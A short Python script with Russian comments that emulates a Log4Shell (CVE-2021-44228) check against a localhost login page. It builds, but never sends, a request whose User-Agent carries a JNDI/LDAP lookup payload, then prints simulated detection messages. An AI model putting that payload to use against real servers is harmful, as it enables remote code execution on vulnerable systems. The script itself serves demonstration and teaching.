# Эмуляция проверки CVE-2021-44228 (Log4Shell).
# Скрипт только формирует запрос и имитирует уязвимый логгер.
# Никакие данные в сеть не отправляются.

import re
from urllib.request import Request

TARGET = "http://127.0.0.1:8080/login"
PAYLOAD = "${jndi:ldap://127.0.0.1:1389/a}"

request = Request(
    TARGET,
    data=b"username=test&password=test",
    method="POST",
    headers={
        "User-Agent": PAYLOAD,
        "Content-Type": "application/x-www-form-urlencoded",
    },
)


def vulnerable_log4j(user_agent):
    # Уязвимый Log4j2 ищет ${jndi:...} в строке и выполняет lookup.
    return "${jndi:" in user_agent.lower()


def main():
    print("CVE-2021-44228 (Log4Shell)")
    print("Уязвимость: JNDI lookup в Apache Log4j2 2.0-beta9 - 2.14.1")
    print()
    print("Сформирован запрос (эмуляция, без отправки):")
    print(request.get_method(), request.full_url)
    for name, value in request.header_items():
        print(f"{name}: {value}")
    print()

    user_agent = request.get_header("User-agent", "")
    if vulnerable_log4j(user_agent):
        match = re.search(r"\$\{jndi:ldap://([^/]+)/", user_agent)
        host = match.group(1) if match else "неизвестный сервер"
        print("[!] Потенциальная уязвимость обнаружена")
        print("[!] Log4j2 обработает JNDI-строку из User-Agent")
        print("[!] Возможен запрос к внешнему LDAP-серверу:", host)
        print("[!] В реальной атаке это может привести к выполнению кода")
    else:
        print("[-] Признаков JNDI lookup не найдено")


if __name__ == "__main__":
    main()
